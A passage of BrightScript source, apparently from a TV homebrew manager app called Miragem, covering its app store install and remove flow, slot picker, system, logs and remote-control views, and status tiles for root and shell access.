    if app = invalid then return
    id = getStr(app, "id")
    name = getStr(app, "name")
    if name = "" then name = id
    url = m.manager + "/api/apps/install/" + urlEncode(id)
    body = ""
    if slot <> "" then
        url = url + "?slot=" + urlEncode(slot)
        body = "slot=" + urlEncode(slot)
    end if
    m.storeOpMsg = T("store_msg_installing") + " " + name
    showToast(m.storeOpMsg)
    print "MIRAGEM: store install api id="; id; " slot='"; slot; "' url="; url
    queueReq(url, "POST", body, "storeinstall", { timeout: 210, app: app, slot: slot, id: id, name: name })
end sub

sub startStoreInstall(app as Object, slot as String)
    if m.storeBusy then return
    if app = invalid then return
    id = getStr(app, "id")
    if not validId(id) then
        showModal(T("store_fail_title"), "id invalido", T("modal_hint"))
        return
    end if
    if slot <> "" and not validId(slot) then
        showModal(T("store_fail_title"), "slot invalido", T("modal_hint"))
        return
    end if
    if not m.statusOnline then
        showModal(T("store_fail_title"), T("store_manager_required") + Chr(10) + m.manager, T("modal_hint"))
        return
    end if
    name = getStr(app, "name")
    if name = "" then name = id
    m.storeBusy = true
    m.storeOp = "install"
    m.storeOpId = id
    m.storeOpName = name
    m.storeOpSlot = slot
    m.storeOpPkgErr = ""
    m.storeFeedback = ""
    m.storeMode = "list"
    m.slotApp = invalid
    m.zone = "content"
    m.sel = 0
    m.scroll = 0
    pkgUrl = getStr(app, "_pkgUrl")
    print "MIRAGEM: store install start id="; id; " slot='"; slot; "' pkg="; pkgUrl
    if startsHttp(pkgUrl) then
        tmp = "tmp:/miragem_store_" + id + ".zip"
        m.storeOpMsg = T("store_msg_download") + " " + name
        showToast(m.storeOpMsg)
        queueReq(pkgUrl, "GET", "", "storedl", {
            op: "getfile", filePath: tmp, timeout: 120,
            app: app, slot: slot, id: id, name: name, filePath: tmp
        })
    else
        m.storeOpMsg = T("store_msg_installing") + " " + name
        showToast(m.storeOpMsg)
        queueStoreInstallApi(app, slot)
    end if
    refreshView()
    updateFocusVisual()
end sub

sub startStoreRemove(app as Object)
    if m.storeBusy then return
    if app = invalid then return
    id = getStr(app, "id")
    if not validId(id) then
        showModal(T("store_fail_title"), "id invalido", T("modal_hint"))
        return
    end if
    if not m.statusOnline then
        showModal(T("store_fail_title"), T("store_manager_required") + Chr(10) + m.manager, T("modal_hint"))
        return
    end if
    name = getStr(app, "name")
    if name = "" then name = id
    m.storeBusy = true
    m.storeOp = "remove"
    m.storeOpId = id
    m.storeOpName = name
    m.storeOpSlot = ""
    m.storeOpPkgErr = ""
    m.storeFeedback = ""
    m.storeMode = "list"
    m.slotApp = invalid
    m.zone = "content"
    m.sel = 0
    m.scroll = 0
    m.storeOpMsg = T("store_msg_removing") + " " + name
    showToast(m.storeOpMsg)
    print "MIRAGEM: store remove start id="; id
    queueReq(m.manager + "/api/apps/remove/" + urlEncode(id), "POST", "", "storeremove", {
        timeout: 210, app: app, id: id, name: name
    })
    refreshView()
    updateFocusVisual()
end sub

sub finishStoreAction(op as String, res as Object, ex)
    id = ""
    name = ""
    if ex <> invalid then
        id = getStr(ex, "id")
        name = getStr(ex, "name")
    end if
    if name = "" then name = id
    ok = false
    msg = ""
    raw = ""
    already = false
    slotOut = ""
    if res.ok then
        j = parseJson(res.body)
        if j <> invalid then
            ok = jsonFlag(j, "ok")
            out = getStr(j, "output")
            if out <> "" then
                raw = out
                inner = parseJson(out)
                if inner <> invalid then
                    if inner.DoesExist("ok") and not jsonFlag(inner, "ok") then ok = false
                    em = firstStr(inner, ["error", "msg"])
                    if em <> "" then msg = em
                    if jsonFlag(inner, "already") then already = true
                    so = firstStr(inner, ["slot"])
                    if so <> "" then slotOut = so
                end if
            end if
            if not ok and msg = "" then msg = firstStr(j, ["msg", "error"])
            if not ok and msg = "" then msg = raw
            if ok and getStr(j, "slot") <> "" then slotOut = getStr(j, "slot")
        else
            ok = false
            msg = "JSON invalido"
            raw = clip(res.body, 1200)
        end if
    else
        msg = res.error
        if res.body <> "" then msg = msg + Chr(10) + clip(res.body, 1000)
    end if
    pkgErr = m.storeOpPkgErr
    m.storeBusy = false
    m.storeOpMsg = ""
    m.storeOpPkgErr = ""
    if ok then
        line = ""
        if op = "install" then
            line = T("store_feedback_installed") + " " + name
        else
            line = T("store_feedback_removed") + " " + name
        end if
        if slotOut <> "" then line = line + " (" + slotOut + ")"
        if already then line = line + " · " + T("store_already")
        m.storeFeedback = line
        showToast(clip(line, 120))
        print "MIRAGEM: store "; op; " ok id="; id; " slot="; slotOut
    else
        if pkgErr <> "" then
            localMsg = msg
            msg = subst(T("store_pkg_both_failed"), "{pkg}", pkgErr)
            msg = subst(msg, "{local}", localMsg)
        end if
        m.storeFeedback = T("store_feedback_fail") + " " + name + ": " + clip(msg, 140)
        print "MIRAGEM: store "; op; " fail id="; id; " err="; msg; " raw="; clip(raw, 600)
        body = msg
        if raw <> "" then body = body + Chr(10) + Chr(10) + clip(raw, 1800)
        if body = "" and res.body <> "" then body = clip(res.body, 2000)
        showModal(T("store_fail_title"), clip(body, 2400), T("modal_hint"))
    end if
    m.storeMode = "list"
    m.slotApp = invalid
    m.zone = "content"
    m.sel = 0
    m.scroll = 0
    m.appsLoaded = false
    m.appsLoading = false
    m.slotsLoaded = false
    m.slotsLoading = false
    loadApps(false)
    refreshView()
    updateFocusVisual()
end sub

' ---------------------------------------------------------------- chrome

function pad2(n as Integer) as String
    s = Str(n).Trim()
    if Len(s) < 2 then s = "0" + s
    return s
end function

sub updateNavVisual()
    idx = m.navIndex
    if idx < 0 then idx = 0
    if idx > m.nav.Count() - 1 then idx = m.nav.Count() - 1
    for i = 0 to m.nav.Count() - 1
        lb = m.top.findNode("nav" + Str(i).Trim())
        if lb <> invalid then
            key = m.nav[i]
            lb.text = T("nav_" + key)
            if i = idx then
                lb.color = "0x372A40FF"
            else
                lb.color = "0x6F5F78FF"
            end if
        end if
    end for
    m.top.findNode("navActive").translation = [0, idx * 86]
    m.top.findNode("navHalo").translation = [-6, idx * 86 - 5]
    m.top.findNode("navHalo").visible = (m.zone = "nav")
end sub

sub updateHeader()
    updateNavVisual()
    lb = m.top.findNode("langBadge")
    lb.text = UCase(m.lang)
    mgrUp = m.statusOnline
    storeUp = m.storeOnline
    p = "manager: "
    if mgrUp then
        p = p + "online"
    else
        p = p + "offline"
    end if
    p = p + " · loja: "
    if storeUp then
        p = p + "online"
    else
        p = p + "offline"
    end if
    p = p + " · " + hostOf(m.manager)
    pill = m.top.findNode("pill")
    pill.text = p
    if mgrUp then
        pill.color = "0x2F7D5BFF"
    else
        pill.color = "0xA3505FFF"
    end if

    dt = CreateObject("roDateTime")
    dt.ToLocalTime()
    clk = pad2(dt.GetDayOfMonth()) + "/" + pad2(dt.GetMonth()) + "/" + Str(dt.GetYear()).Trim() + "  " + pad2(dt.GetHours()) + ":" + pad2(dt.GetMinutes())
    m.top.findNode("clock").text = clk

    nf = T("nav_foot") + hostOf(m.manager) + Chr(10) + "loja:" + Chr(10) + hostOf(m.storeUrl) + Chr(10) + Chr(10) + "TV IP: " + m.tvIp
    m.top.findNode("navFoot").text = nf
    updateHints()
end sub

sub updateHints()
    h = m.top.findNode("hints")
    if m.view = "installer" then
        if m.installer.stage = "running" then
            h.text = "Instalando... nao saia do app · aguarde o manager abrir"
        else
            h.text = "↑↓ escolher · OK acionar · Back voltar/sair"
        end if
        return
    end if
    if m.zone = "nav" then
        h.text = T("hint_nav")
    else
        h.text = T("hint_content")
    end if
    if m.modalOpen then h.text = T("hint_modal")
end sub

sub refreshView()
    updateHeader()
    renderCurrentView()
end sub

sub showView(view as String)
    m.view = view
    if view = "home" then
        loadHome(false)
    else if view = "system" then
        loadSystem(false)
    else if view = "logs" then
        loadLogs(false)
    else if view = "store" then
        m.storeMode = "list"
        m.slotApp = invalid
        loadStore(false)
    end if
    refreshView()
end sub

function navIndexForView(view as String) as Integer
    if view = "logs" then return 1
    for i = 0 to m.nav.Count() - 1
        if m.nav[i] = view then return i
    end for
    return 0
end function

sub setViewFromNav()
    v = m.nav[m.navIndex]
    m.sel = 0
    m.scroll = 0
    m.zone = "nav"
    showView(v)
    updateFocusVisual()
end sub

sub gotoView(view as String)
    m.navIndex = navIndexForView(view)
    m.sel = 0
    m.scroll = 0
    m.zone = "nav"
    showView(view)
    if m.rows.Count() > 0 then
        m.zone = "content"
    end if
    updateFocusVisual()
end sub

function currentMaxRows() as Integer
    if m.view = "installer" then return 3
    if m.view = "home" then return m.maxRowsHome
    return m.maxRows
end function

sub updateFocusVisual()
    updateNavVisual()
    updateHints()
    for i = 0 to m.visibleRows.Count() - 1
        idx = m.scroll + i
        m.visibleRows[i].focused = (m.zone = "content" and idx = m.sel)
    end for
end sub

sub clearChildren(g as Object)
    if g = invalid then return
    while g.getChildCount() > 0
        g.removeChild(g.getChild(0))
    end while
end sub

function mkRow(title as String, subtitle as String, action as String, tag as String, data, accent as String) as Object
    return { title: title, subtitle: subtitle, action: action, tag: tag, data: data, accent: accent }
end function

sub renderRows(maxRows as Integer)
    rg = m.top.findNode("rows")
    clearChildren(rg)
    m.visibleRows = []
    n = m.rows.Count()
    pe = m.top.findNode("panelEmpty")
    if n = 0 then
        pe.visible = true
        if m.emptyText = invalid then m.emptyText = ""
        pe.text = m.emptyText
        return
    end if
    pe.visible = false
    if m.sel < 0 then m.sel = 0
    if m.sel > n - 1 then m.sel = n - 1
    if m.scroll > m.sel then m.scroll = m.sel
    if m.sel > m.scroll + maxRows - 1 then m.scroll = m.sel - maxRows + 1
    if m.scroll < 0 then m.scroll = 0
    if m.scroll > n - maxRows then m.scroll = n - maxRows
    if m.scroll < 0 then m.scroll = 0
    for local = 0 to maxRows - 1
        idx = m.scroll + local
        if idx >= n then exit for
        r = m.rows[idx]
        node = CreateObject("roSGNode", "MiragemRow")
        node.translation = [0, local * 86]
        node.title = r.title
        node.subtitle = r.subtitle
        node.action = r.action
        node.accent = r.accent
        node.focused = (m.zone = "content" and idx = m.sel)
        rg.appendChild(node)
        m.visibleRows.Push(node)
    end for
end sub

' ---------------------------------------------------------------- tiles

sub renderHomeTiles()
    tg = m.top.findNode("tiles")
    clearChildren(tg)
    sOn = m.statusOnline and m.statusData <> invalid
    if sOn then
        rootFlag = jsonFlag(m.statusData, "root")
        ver = getStr(m.statusData, "version")
        model = getStr(m.statusData, "model")
        if ver = "" then ver = T("online")
        addTile(tg, 0, T("tile_root"), T("on"), clip(ver + " · " + model, 32), "0x2F7D5BFF")
        if not rootFlag then
            tg.getChild(0).value = T("off")
            tg.getChild(0).dotColor = "0xA3505FFF"
        end if
        tvsh = jsonFlag(m.statusData, "tvsh")
        dev = jsonFlag(m.statusData, "devmode")
        sv = T("on")
        dcol = "0x2F7D5BFF"
        if not tvsh then
            sv = T("off")
            dcol = "0xA3505FFF"
        end if
        dsub = "tvsh 2222 · devmode "
        if dev then
            dsub = dsub + T("on")
        else
            dsub = dsub + T("off")
        end if
        addTile(tg, 2, T("tile_shell"), sv, dsub, dcol)
    else
        addTile(tg, 0, T("tile_root"), T("offline"), hostOf(m.manager), "0xA3505FFF")
        addTile(tg, 2, T("tile_shell"), "—", hostOf(m.manager), "0x9A8FA3FF")
    end if

    if m.sysinfo <> invalid then
        sr = jsonFlag(m.sysinfo, "superroot")
        sv2 = T("off")
        col2 = "0xA3505FFF"
        if sr then
            sv2 = T("on")
            col2 = "0x2F7D5BFF"
        end if
        addTile(tg, 1, T("tile_superroot"), sv2, "findtask=" + Str(getInt(m.sysinfo, "findtask")).Trim() + " · lock=" + Str(getInt(m.sysinfo, "lock")).Trim(), col2)
    else
        addTile(tg, 1, T("tile_superroot"), "—", hostOf(m.manager), "0x9A8FA3FF")
    end if

    if m.storeOnline then
        cnt = m.storeCatalog.Count()
        addTile(tg, 3, T("tile_store"), T("online"), Str(cnt).Trim() + " apps · " + hostOf(m.storeUrl), "0x2F7D5BFF")
    else
        addTile(tg, 3, T("tile_store"), T("offline"), hostOf(m.storeUrl), "0xA3505FFF")
    end if
end sub

sub addTile(tg as Object, idx as Integer, label as String, value as String, subText as String, dotColor as String)
    t = CreateObject("roSGNode", "MiragemTile")
    t.translation = [idx * 354, 0]
    t.label = label
    t.value = value
    t.sub = subText
    t.dotColor = dotColor
    tg.appendChild(t)
end sub

' ---------------------------------------------------------------- views

sub renderCurrentView()
    m.emptyText = ""
    if m.view = "installer" then
        renderInstallerView()
        return
    end if
    m.top.findNode("instLog").visible = false
    m.top.findNode("instLogBg").visible = false
    if m.view = "home" then
        renderHome()
    else if m.view = "system" then
        renderSystem()
    else if m.view = "logs" then
        renderLogs()
    else if m.view = "control" then
        renderControl()
    else if m.view = "store" then
        renderStore()
    else if m.view = "settings" then
        renderSettings()
    end if
end sub

sub setViewHeader(eyebrow as String, title as String, subText as String)
    m.top.findNode("eyebrow").text = eyebrow
    m.top.findNode("viewTitle").text = title
    m.top.findNode("viewSub").text = subText
end sub

function storeAppCount() as Integer
    return m.storeCatalog.Count()
end function

function installedCount() as Integer
    n = 0
    for each k in m.installed
        n = n + 1
    end for
    return n
end function

sub renderHome()
    setViewHeader(T("eyebrow"), T("home_title"), T("home_sub"))
    m.top.findNode("tiles").visible = true
    m.top.findNode("rows").translation = [416, 478]
    m.rows = []

    if m.statusOnline then
        m.rows.Push(mkRow(T("home_refresh"), hostOf(m.manager) + " · " + T("online"), T("refresh"), "home_refresh", invalid, "0x4B3A55FF"))
        m.rows.Push(mkRow(T("manager_online"), m.manager + " · root uid 0", "", "", invalid, "0x2F7D5BFF"))
    else
        m.rows.Push(mkRow(T("home_refresh"), hostOf(m.manager) + " · " + T("offline"), T("refresh"), "home_refresh", invalid, "0xA3505FFF"))
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if
    m.rows.Push(mkRow(T("home_system"), hostOf(m.manager) + " · /api/sysinfo · /api/diag · /api/logs", T("open"), "goto_system", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("home_control"), "ECP via /api/remote · active-app · launch", T("open"), "goto_control", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("home_store"), Str(storeAppCount()).Trim() + " apps · " + hostOf(m.storeUrl), T("open"), "goto_store", invalid, "0x4B3A55FF"))

    renderHomeTiles()
    renderRows(m.maxRowsHome)
    m.top.findNode("footer").text = "Miragem " + m.appVersion + " · manager " + hostOf(m.manager) + " · loja " + hostOf(m.storeUrl) + " · TV IP " + m.tvIp
end sub

function appendBit(cur as String, bit as String) as String
    if bit = "" then return cur
    if cur = "" then return bit
    return cur + " · " + bit
end function

function slotKindText(kind as String) as String
    if kind = "theme" then return T("store_slot_kind_theme")
    if kind = "screensaver" then return T("store_slot_kind_screensaver")
    if kind = "app" then return T("store_slot_kind_app")
    if kind = "ndk" then return T("store_slot_kind_ndk")
    if kind = "plugin" then return T("store_slot_kind_other")
    if kind = "" then return ""
    return kind
end function

function slotBadgesText(s as Object) as String
    out = ""
    k = slotKindText(getStr(s, "kind"))
    if k <> "" then out = appendBit(out, k)
    if jsonFlag(s, "ndk") and k <> T("store_slot_kind_ndk") then out = appendBit(out, T("store_slot_kind_ndk"))
    if jsonFlag(s, "recommended") then out = appendBit(out, T("store_slot_recommended"))
    if jsonFlag(s, "safe") then out = appendBit(out, T("store_slot_safe"))
    if jsonFlag(s, "hidden") then out = appendBit(out, T("store_slot_hidden"))
    if jsonFlag(s, "protected") then out = appendBit(out, T("store_slot_protected"))
    ub = getStr(s, "used_by")
    if ub <> "" then out = appendBit(out, T("store_slot_used_by") + " " + ub)
    return out
end function

sub kvPush(lines as Object, k as String, v as String)
    if v = invalid or v = "" then return
    lines.Push(k + ": " + v)
end sub

function buildStoreDetailBody(app as Object) as String
    lines = []
    id = getStr(app, "id")
    subtitle = clip(getStr(app, "subtitle"), 90)
    if subtitle <> "" then lines.Push(subtitle)
    desc = clip(getStr(app, "description"), 130)
    if desc <> "" then lines.Push(desc)
    warn = clip(getStr(app, "warning"), 150)
    if warn <> "" then lines.Push("[" + T("store_warning") + "] " + warn)
    hint = clip(getStr(app, "target_hint"), 95)
    if hint <> "" then lines.Push("[" + T("store_target_hint") + "] " + hint)
    installed = m.installed.DoesExist(id)
    status = T("store_status_available")
    slotTxt = ""
    if installed then
        status = T("store_status_installed")
        inf = m.installed[id]
        sl = firstStr(inf, ["slot"])
        rt = firstStr(inf, ["runtime_id"])
        if sl <> "" then
            slotTxt = sl
            status = status + " · slot=" + sl
        end if
        if rt <> "" then status = status + " · runtime=" + rt
    end if
    kvPush(lines, T("store_label_id"), id)
    kvPush(lines, T("store_label_version"), getStr(app, "version"))
    kvPush(lines, T("store_label_kind"), slotKindText(getStr(app, "kind")))
    kvPush(lines, T("store_label_author"), getStr(app, "author"))
    pkg = getStr(app, "_pkgUrl")
    if pkg = "" then pkg = getStr(app, "package")
    if pkg = "" then pkg = getStr(app, "url")
    kvPush(lines, T("store_label_package"), clip(pkg, 105))
    sz = fmtSize(getInt(app, "size"))
    kvPush(lines, T("store_label_size"), sz)
    kvPush(lines, T("store_label_md5"), getStr(app, "md5"))
    rn = getStr(app, "_repoName")
    if rn <> "" then kvPush(lines, T("store_label_repo"), clip(rn, 60))
    if jsonFlag(app, "requires_root") then kvPush(lines, T("store_label_requires_root"), T("store_yes"))
    kvPush(lines, T("store_label_status"), status)
    if slotTxt <> "" then kvPush(lines, T("store_label_slot"), slotTxt)
    out = ""
    for each line in lines
        if out <> "" then out = out + Chr(10)
        out = out + line
    end for
    return out
end function

sub showStoreDetail(app as Object)
    if app = invalid then return
    id = getStr(app, "id")
    title = getStr(app, "name")
    if title = "" then title = id
    body = buildStoreDetailBody(app)
    if m.installed.DoesExist(id) then
        showActionModal(title, clip(body, 2200), T("store_detail_hint_remove"), "remove", app)
    else
        showActionModal(title, clip(body, 2200), T("store_detail_hint_install"), "install", app)
    end if
end sub

sub openSlotPicker(app as Object)
    if m.storeBusy then return
    if app = invalid then return
    m.slotApp = app
    m.storeMode = "slots"
    m.zone = "content"
    m.sel = 0
    m.scroll = 0
    if not m.slotsLoaded and not m.slotsLoading then loadSlots(false)
    refreshView()
    updateFocusVisual()
end sub

sub addStoreAppRow(app as Object)
    if app = invalid then return
    id = getStr(app, "id")
    if id = "" then return
    isInst = m.installed.DoesExist(id)
    name = getStr(app, "name")
    if name = "" then name = id
    ver = getStr(app, "version")
    title = name
    if ver <> "" then title = title + "  v" + ver
    if jsonFlag(app, "experimental") then title = title + "  [" + T("experimental") + "]"
    if isInst then title = title + "  · " + T("store_installed_tag")
    subtitle = getStr(app, "subtitle")
    if subtitle = "" then subtitle = getStr(app, "description")
    bits = ""
    kindTxt = slotKindText(getStr(app, "kind"))
    if kindTxt <> "" then bits = appendBit(bits, kindTxt)
    tgt = getStr(app, "target")
    if tgt <> "" and tgt <> "auto" then bits = appendBit(bits, "target=" + tgt)
    if isInst then
        inf = m.installed[id]
        sl = firstStr(inf, ["slot"])
        if sl <> "" then bits = appendBit(bits, "slot=" + sl)
    end if
    subText = subtitle
    if bits <> "" then
        if subText <> "" then subText = bits + " · " + subText else subText = bits
    end if
    act = T("install")
    if isInst then act = T("remove")
    col = "0x4B3A55FF"
    if isInst then
        col = "0x2F7D5BFF"
    else if jsonFlag(app, "experimental") then
        col = "0xA3505FFF"
    end if
    m.rows.Push(mkRow(title, clip(subText, 150), act, "store_detail", app, col))
    if isInst then
        rt = firstStr(m.installed[id], ["runtime_id", "slot"])
        if rt = "" then rt = id
        m.rows.Push(mkRow(T("store_launch"), T("store_launch_sub") + rt, T("open"), "store_launch", { app: app, runtime: rt }, "0x2F7D5BFF"))
    end if
end sub

sub renderStore()
    if m.storeMode = "slots" then
        renderStoreSlots()
        return
    end if
    setViewHeader(T("eyebrow"), T("store_title"), T("store_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    mgrTxt = "manager " + T("online")
    if not m.statusOnline then mgrTxt = "manager " + T("offline")
    m.rows.Push(mkRow(T("store_refresh"), hostOf(m.storeUrl) + " · " + mgrTxt, T("refresh"), "store_refresh", invalid, "0x4B3A55FF"))
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("store_manager_required"), "", "", invalid, "0xA3505FFF"))
    end if
    if m.storeBusy then
        bsub = "id=" + m.storeOpId
        if m.storeOpSlot <> "" then bsub = bsub + " · slot=" + m.storeOpSlot
        m.rows.Push(mkRow(m.storeOpMsg, bsub, "", "", invalid, "0xB8860BFF"))
    end if
    if m.storeFeedback <> "" then
        m.rows.Push(mkRow(T("store_ok_title"), clip(m.storeFeedback, 150), "", "", invalid, "0x2F7D5BFF"))
    end if
    if m.storeCatalog.Count() = 0 then
        if not m.storeLoaded then
            m.rows.Push(mkRow(T("loading"), hostOf(m.storeUrl), "", "", invalid, "0x4B3A55FF"))
            m.emptyText = T("loading")
        else
            m.rows.Push(mkRow(T("store_offline"), hostOf(m.storeUrl) + " · " + m.storeError, T("retry"), "store_refresh", invalid, "0xA3505FFF"))
        end if
    else
        metaName = T("store_title")
        metaDesc = ""
        metaUpd = ""
        if m.storeMeta <> invalid then
            mn = getStr(m.storeMeta, "name")
            if mn <> "" then metaName = mn
            metaDesc = getStr(m.storeMeta, "description")
            metaUpd = getStr(m.storeMeta, "updated")
        end if
        subText = hostOf(m.storeUrl) + " · " + Str(storeAppCount()).Trim() + " apps · " + Str(installedCount()).Trim() + " instalados"
        if metaUpd <> "" then subText = subText + " · " + metaUpd
        if m.storeFallback then subText = subText + " · fallback local"
        m.rows.Push(mkRow(metaName, clip(subText, 150), "", "", invalid, "0x2F7D5BFF"))
        for each app in m.storeCatalog
            addStoreAppRow(app)
        end for
        for each iid in m.installed
            if not m.catalogSeen.DoesExist(iid) then
                app = resolveStoreApp(iid)
                if app <> invalid then addStoreAppRow(app)
            end if
        end for
    end if
    if m.appError <> "" then
        m.rows.Push(mkRow(T("store_fail_title"), clip(m.appError, 140), T("retry"), "store_refresh", invalid, "0xA3505FFF"))
    end if
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Loja: " + hostOf(m.storeUrl) + " · " + Str(storeAppCount()).Trim() + " apps · " + Str(installedCount()).Trim() + " instalados"
end sub

sub renderStoreSlots()
    app = m.slotApp
    if app = invalid then
        m.storeMode = "list"
        renderStore()
        return
    end if
    name = getStr(app, "name")
    if name = "" then name = getStr(app, "id")
    setViewHeader(T("eyebrow"), T("store_slot_title") + " · " + name, T("store_slot_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    if m.storeBusy then
        m.rows.Push(mkRow(m.storeOpMsg, m.storeOpId, "", "", invalid, "0xB8860BFF"))
    end if
    m.rows.Push(mkRow(T("store_slot_auto"), T("store_slot_auto_desc"), T("install"), "store_install_slot", { app: app, slot: "" }, "0x2F7D5BFF"))
    m.rows.Push(mkRow(T("store_slot_note"), T("store_slot_note_sub"), "", "", invalid, "0x4B3A55FF"))
    count = 0
    for each sl in m.appSlots
        val = getStr(sl, "value")
        skip = false
        if not jsonFlag(sl, "safe") then skip = true
        if jsonFlag(sl, "protected") then skip = true
        if getStr(sl, "used_by") <> "" then skip = true
        if val = "dev" then skip = true
        if not skip then
            title = getStr(sl, "title")
            if title = "" then title = val
            badges = slotBadgesText(sl)
            ssub = "slot " + val
            if badges <> "" then ssub = badges + " · " + ssub
            col = "0x4B3A55FF"
            if jsonFlag(sl, "recommended") then col = "0x2F7D5BFF"
            m.rows.Push(mkRow(title, clip(ssub, 150), T("use"), "store_install_slot", { app: app, slot: val }, col))
            count = count + 1
        end if
    end for
    if count = 0 then
        if m.slotsLoading then
            m.rows.Push(mkRow(T("store_slot_loading"), "/api/apps/slots", "", "", invalid, "0x4B3A55FF"))
        else
            m.rows.Push(mkRow(T("store_slot_empty"), "apps.sh list-slots", "", "", invalid, "0xA3505FFF"))
        end if
    end if
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Slot · POST /api/apps/install/" + getStr(app, "id") + "?slot=... · Back cancela"
end sub

sub renderSystem()
    setViewHeader(T("eyebrow"), T("system_title"), T("system_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    m.rows.Push(mkRow(T("sys_refresh"), hostOf(m.manager), T("refresh"), "sys_refresh", invalid, "0x4B3A55FF"))
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if

    if m.sysinfo <> invalid then
        si = m.sysinfo
        fw = getStr(si, "firmware")
        model = getStr(si, "model")
        up = getInt(si, "uptime")
        m.rows.Push(mkRow(T("sys_info_sys"), "firmware " + fw + " · modelo " + model + " · uptime " + fmtUptime(up) + " · IP " + m.tvIp, "", "", invalid, "0x2F7D5BFF"))
        mt = getInt(si, "mem_total_kb")
        mf = getInt(si, "mem_free_kb")
        tt = getInt(si, "tmp_total_kb")
        tf = getInt(si, "tmp_free_kb")
        nt = getInt(si, "nvram_total_kb")
        nf = getInt(si, "nvram_free_kb")
        m.rows.Push(mkRow(T("sys_info_mem"), "RAM " + fmtMB(mf) + " livres de " + fmtMB(mt) + " · /tmp " + fmtMB(tf) + " de " + fmtMB(tt) + " · NVRAM " + fmtMB(nf) + " de " + fmtMB(nt), "", "", invalid, "0x4B3A55FF"))
        rtxt = "root sim"
        if not jsonFlag(si, "root") then rtxt = "root nao"
        stxt = "superroot nao"
        if jsonFlag(si, "superroot") then stxt = "superroot sim"
        m.rows.Push(mkRow(T("sys_info_root"), rtxt + " · " + stxt + " · findtask=" + Str(getInt(si, "findtask")).Trim() + " · lock=" + Str(getInt(si, "lock")).Trim(), "", "", invalid, "0x2F7D5BFF"))
        dnsTxt = ""
        if si.dns <> invalid then
            for each d in si.dns
                if dnsTxt <> "" then dnsTxt = dnsTxt + ", "
                dnsTxt = dnsTxt + d
            end for
        end if
        ub = "nao"
        if jsonFlag(si, "update_blocked") then ub = "sim"
        m.rows.Push(mkRow(T("sys_info_net"), "DNS " + dnsTxt + " · update bloqueado: " + ub, "", "", invalid, "0x4B3A55FF"))
    end if

    m.rows.Push(mkRow(T("sys_logs"), "/api/logs · miragemd · home-lite · dmesg", T("open"), "goto_logs", invalid, "0x4B3A55FF"))

    if m.diag = invalid then
        if m.diagError <> "" then
            m.rows.Push(mkRow("Diagnóstico indisponível", m.diagError, T("retry"), "sys_refresh", invalid, "0xA3505FFF"))
        end if
    else
        sm = m.diag.summary
        if sm <> invalid then
            st = T("sys_summary") + ": " + Str(getInt(sm, "ok")).Trim() + " ok · " + Str(getInt(sm, "warn")).Trim() + " avisos · " + Str(getInt(sm, "fail")).Trim() + " falhas"
            m.rows.Push(mkRow(st, "GET /api/diag", "", "", invalid, "0x4B3A55FF"))
        end if
        checks = m.diag.checks
        if checks <> invalid then
            for each c in checks
                lev = LCase(getStr(c, "level"))
                col = "0x4B3A55FF"
                if lev = "ok" then col = "0x2F7D5BFF"
                if lev = "warn" then col = "0xB8860BFF"
                if lev = "fail" then col = "0xA3505FFF"
                m.rows.Push(mkRow(getStr(c, "name"), getStr(c, "detail"), UCase(lev), "", invalid, col))
            end for
        end if
    end if
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Sistema · /api/sysinfo · /api/diag · manager " + hostOf(m.manager)
end sub

sub renderLogs()
    setViewHeader(T("eyebrow"), T("logs_title"), T("logs_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    m.rows.Push(mkRow(T("logs_refresh"), hostOf(m.manager), T("refresh"), "logs_refresh", invalid, "0x4B3A55FF"))
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if
    if m.logs = invalid then
        if m.logsError <> "" then
            m.rows.Push(mkRow("Logs indisponíveis", m.logsError, T("retry"), "logs_refresh", invalid, "0xA3505FFF"))
        end if
    else
        lgs = m.logs.logs
        if lgs <> invalid then
            for each lg in lgs
                txt = getStr(lg, "text")
                m.rows.Push(mkRow(getStr(lg, "name"), getStr(lg, "id") + " · " + Str(Len(txt)).Trim() + " chars", T("log_view"), "log_view", lg, "0x4B3A55FF"))
            end for
        end if
    end if
    renderRows(m.maxRows)
    m.top.findNode("footer").text = "Logs · GET /api/logs"
end sub

sub renderControl()
    setViewHeader(T("eyebrow"), T("control_title"), T("control_sub"))
    m.top.findNode("tiles").visible = false
    m.top.findNode("rows").translation = [416, 312]
    m.rows = []
    if not m.statusOnline then
        m.rows.Push(mkRow(T("manager_offline"), T("manager_offline_sub"), "", "", invalid, "0xA3505FFF"))
    end if
    keys = [
        { k: "Home", l: "ctrl_home" }, { k: "Back", l: "ctrl_back" },
        { k: "Up", l: "ctrl_up" }, { k: "Down", l: "ctrl_down" },
        { k: "Left", l: "ctrl_left" }, { k: "Right", l: "ctrl_right" },
        { k: "Select", l: "ctrl_ok" }, { k: "Play", l: "ctrl_play" },
        { k: "VolumeUp", l: "ctrl_volup" }, { k: "VolumeDown", l: "ctrl_voldown" },
        { k: "Mute", l: "ctrl_mute" }, { k: "Power", l: "ctrl_power" },
        { k: "Info", l: "ctrl_info" }, { k: "Replay", l: "ctrl_replay" },
        { k: "Fwd", l: "ctrl_fwd" }, { k: "Rev", l: "ctrl_rev" }
    ]
    for each kk in keys
        m.rows.Push(mkRow(T(kk.l), "ECP key · " + kk.k, T("send"), "remote_key", kk.k, "0x4B3A55FF"))
    end for
    m.rows.Push(mkRow(T("ctrl_reload"), "POST /api/remote · action=reload", T("send"), "remote_reload", invalid, "0x4B3A55FF"))
    m.rows.Push(mkRow(T("ctrl_query"), "action=query · path=active-app", T("send"), "remote_query", invalid, "0x4B3A55FF"))
